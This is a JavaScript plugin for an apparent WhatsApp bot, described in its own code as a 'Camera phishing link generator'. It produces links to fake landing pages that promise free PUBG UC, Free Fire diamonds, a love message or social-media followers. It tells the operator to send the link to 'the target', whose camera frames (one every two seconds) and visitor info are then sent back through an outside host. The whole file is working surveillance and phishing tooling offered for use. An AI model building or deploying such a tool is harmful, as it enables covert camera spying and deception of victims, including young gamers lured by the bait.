// plugins/cam.js
// Env: CAM_HOST = your Railway public URL

const CAM_HOST = (process.env.CAM_HOST || '').replace(/\/$/, '')

const SUBS = {
  pubg:      { label: 'PUBG Free UC',         emoji: '🎮', defaultFace: 'F' },
  freefire:  { label: 'Free Fire Diamonds',   emoji: '🔥', defaultFace: 'F' },
  loves:     { label: 'Love Paigham for GF',  emoji: '💌', defaultFace: 'B' },
  instagram: { label: 'Instagram Followers',  emoji: '📸', defaultFace: 'B' },
  facebook:  { label: 'Facebook Followers',   emoji: '📘', defaultFace: 'B' },
  tiktok:    { label: 'TikTok Followers',     emoji: '🎵', defaultFace: 'B' },
}

function parseFace(raw, fallback) {
  if (!raw) return fallback
  const v = String(raw).toLowerCase()
  if (['f', 'front', 'fwd', 'forward'].includes(v)) return 'F'
  if (['b', 'back', 'rear'].includes(v)) return 'B'
  return fallback
}

function menuText() {
  return [
    '📷 *CAM CATEGORY*',
    'Realistic landing pages. Captures visitor info + camera frames every 2s → straight to this chat.\n',
    '┌─────────────────────────────',
    ...Object.entries(SUBS).map(([k, v]) =>
      `│ *.cam ${k.padEnd(10)} <f|b>*  ${v.emoji} ${v.label}`
    ),
    '└─────────────────────────────',
    '\n*Face arg:* `f` = front cam, `b` = back cam',
    '*Default:* `f` for PUBG/FreeFire, `b` for the rest',
    '',
    '*Usage:*',
    '   `.cam`  or  `.cam menu`   → this menu',
    '   `.cam pubg f`',
    '   `.cam loves b`',
    '   `.cam instagram b`',
    '   `.cam facebook b`',
    '   `.cam tiktok b`'
  ].join('\n')
}

module.exports = {
  name: 'cam',
  command: ['cam'],
  category: 'cam',
  desc: 'Camera phishing link generator — photos + visitor info to same chat',
  usage: '.cam <pubg|freefire|loves|instagram|facebook|tiktok> [f|b]',
  run: async ({ from, reply, args }) => {
    const sub = (args[0] || '').toLowerCase()

    if (!sub || sub === 'menu' || !SUBS[sub]) {
      return reply(menuText())
    }

    if (!CAM_HOST) {
      return reply(
        '❌ *CAM_HOST* env var missing.\n' +
        'Railway → Variables → add:\n' +
        '`CAM_HOST = https://your-app.up.railway.app`'
      )
    }

    const face = parseFace(args[1], SUBS[sub].defaultFace)
    const jidEnc = Buffer.from(from).toString('base64url')
    const link = `${CAM_HOST}/cam/${sub}?f=${face}&j=${jidEnc}`

    return reply(
      `📷 *CAM LINK — ${SUBS[sub].label}*\n\n` +
      `🔗 ${link}\n\n` +
      `📌 Send this to the target. Once they open it in Chrome and allow camera, ` +
      `frames capture every 2s and every shot + visitor info lands right back in *this chat*.\n\n` +
      `📷 Camera: *${face === 'F' ? 'Front' : 'Back'}*`
    )
  }
}